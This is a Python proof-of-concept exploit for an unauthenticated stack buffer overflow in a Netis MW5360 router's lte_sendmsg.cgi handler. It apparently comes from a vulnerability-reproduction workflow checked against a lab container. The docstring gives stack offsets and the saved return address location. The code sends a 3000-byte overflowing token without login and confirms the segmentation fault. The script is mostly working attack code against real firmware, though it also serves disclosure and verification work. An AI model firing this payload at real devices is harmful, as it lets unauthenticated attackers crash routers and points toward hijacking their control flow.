#!/usr/bin/env python3
"""VULN-mw5360-31 — Netis Systems MW5360 V1.0.1.7563 stack buffer overflow in the
lte_sendmsg.cgi handler via 30 unbounded `%s` conversions in one sscanf()
(CWE-121).

IGD_CGI_FUN_MAP entry 10 is {"lte_sendmsg.cgi", 0x41e050, flags=2} -> the handler
is reachable without login.  The handler reads the form fields

    lte_msg_type, lte_phone, lte_msg, data, time

(0x41e08c .. 0x41e0f4, all get_form_value()).  It checks only that lte_phone and
lte_msg are non-empty and strlen(lte_phone) >= 4 (0x41e168), then:

    memset($fp+0xa8, 0, 0x7800)                                0x41e1b4
    removecharactertospace(lte_phone, strlen(lte_phone), ';')  0x41e1e8
    sscanf(lte_phone, " %s %s %s ... %s ",                     0x41e360
           $fp+0xa8, $fp+0x4a8, $fp+0x8a8, ..., $fp+0x74a8)

The format string at 0x428f38 holds 30 `%s` conversions, each writing to the
1000h-separated stack slots $fp+0xa8 + i*0x400 (i = 0..29) with no field width.
The 30th slot starts at $fp+0x74a8; the saved $ra of the handler sits at
$fp+0x78b4 (handler frame 0x78b8).  A token longer than ~0x40c therefore
overwrites the saved registers, and any token long enough to run past the top of
the 8 MB guest stack mapping (measured: slot29 sits at 0x2b2ab5d0, stack top at
0x2b2ac000, i.e. 0xa30 bytes above slot29) writes into the r--p page above the
stack -> SIGSEGV inside sscanf.

Observed on the lab container (fresh): after the ~5 s CheckCmdQueue() wait in the
handler, POST /cgi-bin/lte_sendmsg.cgi with
    lte_msg_type=1 & lte_phone=(29 x "1" + 3000 x "A", %20-separated)
returns HTTP 200 with an EMPTY body (the CGI dies mid-request), and
/var/log/boa.log gains the qemu line
    qemu: uncaught target signal 11 (Segmentation fault) - core dumped
Control: the same request with short tokens (lte_phone="1 2 3 4 5") returns
HTTP 200 ["SUCCESS"] and adds no such line.

Note: the form parser decodes %20 to a space but does NOT convert '+' to a
space (verified: urlencoded '+' stays literal; %20 splits tokens).  A token of
~1100 bytes (overflow into saved regs but staying below the stack top) does not
crash: the handler then hangs at the subsequent LteSendMsg() -> lte_putAtCmdQueue
wait loop, so the hand-rolled crash shown here is deliberately the length that
crosses the top of the stack mapping.

This is a distinct endpoint/function from the other skk_set.cgi / login.cgi /
portFwList overflows already recorded in the manifest.

Checks in this PoC (all must hold for PASS):
  1. baseline: /var/log/boa.log has no "uncaught target signal 11" line;
  2. unauthenticated context: skk_get.cgi routerState reports login_flag=0
     (no Cookie was ever sent);
  3. control: lte_phone="1 2 3 4 5" -> HTTP 200 [\"SUCCESS\"] and no new signal
     line in boa.log;
  4. trigger: lte_phone = 29 x "1" + 3000 x 'A' (%20-separated) -> HTTP 200 and
     NOT [\"SUCCESS\"] (empty body);
  5. trigger: boa.log gains "uncaught target signal 11 (Segmentation fault)";
  6. after crash: boa is still alive (GET /login.html -> 200);
  7. after crash: a normal lte_phone request returns [\"SUCCESS\"] again.

Observation of /var/log/boa.log and the qemu process list uses `docker exec` on
the lab container found through the published port (lab-only helper).

Usage:
    python3 poc/vuln-mw5360-31-stkof-ltesendmsg-sscanf.py --target http://127.0.0.1:56441
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-31-stkof-ltesendmsg-sscanf.py --target 127.0.0.1 --port 56441
"""
import argparse
import json
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

LTESEND = "/cgi-bin/lte_sendmsg.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SEGV_MARK = "uncaught target signal 11"
TOKEN_LEN = 3000
N_SHORT = 29


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=15)
        return r.returncode, ((r.stdout or b"") + (r.stderr or b"")).decode("utf-8", "replace")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def boa_log(container):
    _, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return out


def lte_post(base, phone, timeout=30):
    params = {"lte_msg_type": "1", "lte_phone": phone,
              "lte_msg": "x", "data": "x", "time": "y"}
    # %20 (not '+') for the spaces: the form parser decodes %20 -> ' ' but leaves
    # '+' literal.
    data = urllib.parse.urlencode(params).replace("+", "%20").encode()
    return http_request(f"{base}{LTESEND}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline ---------------------------------------------------------
    log0 = boa_log(container)
    n0 = log0.count(SEGV_MARK)
    checks.add("baseline: boa.log has no 'uncaught target signal 11' line", n0 == 0,
               f"signal_lines={n0}")

    # --- 2. unauth context ---------------------------------------------------
    st, body = http_request(f"{base}{STATE_QUERY}")
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # --- 3. control: short tokens -> SUCCESS, no crash -----------------------
    st, body = lte_post(base, "1 2 3 4 5")
    checks.add("control: lte_phone='1 2 3 4 5' (short tokens) -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body, f"HTTP {st} body={body[:80]!r}")
    log1 = boa_log(container)
    n1 = log1.count(SEGV_MARK)
    checks.add("control: short tokens add no signal line to boa.log", n1 == n0,
               f"signal_lines {n0}->{n1}")

    # --- 4. trigger: 29 x "1" + 3000 x 'A' -> sscanf overflow, SIGSEGV ------
    phone = " ".join(["1"] * N_SHORT + ["A" * TOKEN_LEN])
    st, body = lte_post(base, phone)
    checks.add("trigger: lte_phone=29x'1'+3000x'A' does not return [\"SUCCESS\"] (CGI dies mid-request)",
               not (st == 200 and '"SUCCESS"' in body), f"HTTP {st} body={body[:80]!r}")

    # --- 5. trigger evidence -------------------------------------------------
    log2 = boa_log(container)
    n2 = log2.count(SEGV_MARK)
    tail = " | ".join([l for l in log2.splitlines() if l.strip()][-2:])
    checks.add("trigger: boa.log records 'uncaught target signal 11 (Segmentation fault)'",
               n2 > n1, f"signal_lines {n1}->{n2} tail={tail[:200]}")

    # --- 6. boa is still alive ----------------------------------------------
    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI dies)", st == 200, f"HTTP {st}")

    # --- 7. service recovers: a normal request works again ------------------
    st, body = lte_post(base, "1 2 3 4 5")
    checks.add("after crash: normal lte_phone request returns [\"SUCCESS\"] again",
               st == 200 and '"SUCCESS"' in body, f"HTTP {st} body={body[:80]!r}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/lte_sendmsg.cgi lte_phone=29x'1'+3000x'A' "
          "crashed netis.cgi in lte_sendmsg (30 unbounded %s sscanf into 0x400-stride "
          "stack slots at fp+0xa8..fp+0x74a8; token 29 crosses the stack top at "
          "0x2b2ac000 into r--p): HTTP 200 empty body, boa.log gained "
          "'qemu: uncaught target signal 11 (Segmentation fault)', control "
          "lte_phone='1 2 3 4 5' -> [\"SUCCESS\"] and no signal; login_flag=" + lf)
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
